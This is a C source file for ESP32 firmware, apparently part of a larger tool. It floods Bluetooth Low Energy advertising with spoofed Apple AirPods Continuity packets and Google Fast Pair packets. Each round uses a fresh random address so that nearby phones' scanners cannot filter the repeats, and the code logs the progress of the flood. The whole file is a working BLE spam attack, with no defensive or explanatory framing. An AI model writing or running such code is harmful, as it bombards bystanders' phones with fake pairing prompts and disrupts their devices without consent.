/*
 * ble_spam.c — raw BLE advertising flood (Apple Continuity + Fast Pair).
 *
 * Bluedroid only; BLE-only controller mode. Random resolvable-ish address per
 * round so the scanner cannot dedupe us.
 */
#include "esp_bt.h"
#include "esp_bt_main.h"
#include "esp_gap_ble_api.h"
#include "esp_log.h"
#include "esp_random.h"
#include "esp_timer.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "spyscan_out.h"
#include <string.h>

static const char *TAG = "ble";

/* 31 bytes. Continuity proximity-pair, AirPods Gen 2 model. */
static const uint8_t AIRPODS[] = {
    0x1E, 0xFF, 0x4C, 0x00, 0x07, 0x19, 0x07, 0x02, 0x20, 0x75, 0xAA,
    0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12, 0x12, 0x12, 0x12,
    0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x12, 0x12};
/* Fast Pair service data. 0x112233 is a placeholder model ID. */
static const uint8_t FASTPAIR[] = {0x03, 0x03, 0x2C, 0xFE, 0x06, 0x16, 0x2C,
                                   0xFE, 0x11, 0x22, 0x33, 0x02, 0x0A, 0x00};

static bool s_bt_up = false;

static esp_ble_gap_ext_adv_params_t EXT_ADV = {
    .type = ESP_BLE_GAP_SET_EXT_ADV_PROP_LEGACY_IND,
    .interval_min = 0x20,
    .interval_max = 0x20,
    .channel_map = ADV_CHNL_ALL,
    .own_addr_type = BLE_ADDR_TYPE_RANDOM,
    .filter_policy = ADV_FILTER_ALLOW_SCAN_ANY_CON_ANY,
    .primary_phy = ESP_BLE_GAP_PHY_1M,
    .secondary_phy = ESP_BLE_GAP_PHY_1M,
    .sid = 0,
    .scan_req_notif = false,
};

bool ble_up(void) {
  if (s_bt_up)
    return true;

  esp_bt_controller_config_t cfg = BT_CONTROLLER_INIT_CONFIG_DEFAULT();
  if (esp_bt_controller_init(&cfg) != ESP_OK)
    return false;
  if (esp_bt_controller_enable(ESP_BT_MODE_BLE) != ESP_OK)
    return false;
  if (esp_bluedroid_init() != ESP_OK)
    return false;
  if (esp_bluedroid_enable() != ESP_OK)
    return false;
  s_bt_up = true;
  ESP_LOGI(TAG, "BLE controller up");
  return true;
}

void ble_down(void) {
  if (!s_bt_up)
    return;
  uint8_t inst = 0;
  esp_ble_gap_ext_adv_stop(1, &inst);
  esp_bluedroid_disable();
  esp_bluedroid_deinit();
  esp_bt_controller_disable();
  esp_bt_controller_deinit();
  s_bt_up = false;
}

static void adv_once(const uint8_t *data, size_t len, const esp_bd_addr_t rand_a) {
  uint8_t inst = 0;
  esp_ble_gap_ext_adv_set_params(inst, &EXT_ADV);
  esp_ble_gap_ext_adv_set_rand_addr(inst, (uint8_t *)rand_a);
  esp_ble_gap_config_ext_adv_data_raw(inst, (uint32_t)len, data);
  vTaskDelay(pdMS_TO_TICKS(10));
  esp_ble_gap_ext_adv_t ext_adv = {
      .instance = inst,
      .duration = 0,
      .max_events = 0,
  };
  esp_err_t be = esp_ble_gap_ext_adv_start(1, &ext_adv);
  sc_tx_log("ble_spam", (int)be);
  vTaskDelay(pdMS_TO_TICKS(60));
  esp_ble_gap_ext_adv_stop(1, &inst);
  vTaskDelay(pdMS_TO_TICKS(15));
}

void ble_flood(uint16_t rounds) {
  if (!ble_up()) {
    sc_out("X,%lu,ble,0,no_controller\n",
           (unsigned long)(esp_timer_get_time() / 1000));
    return;
  }
  for (uint16_t r = 0; r < rounds; r++) {
    esp_bd_addr_t a;
    for (int i = 0; i < 6; i++)
      a[i] = esp_random() & 0xFF;
    a[0] |= 0xC0; /* static random address */

    adv_once(AIRPODS, sizeof AIRPODS, a);
    adv_once(FASTPAIR, sizeof FASTPAIR, a);

    if (r % 4 == 0)
      sc_out("X,%lu,ble,%u,run\n", (unsigned long)(esp_timer_get_time() / 1000),
             r);
    vTaskDelay(pdMS_TO_TICKS(20));
  }
  sc_out("X,%lu,ble,%u,done\n", (unsigned long)(esp_timer_get_time() / 1000),
         rounds);
}
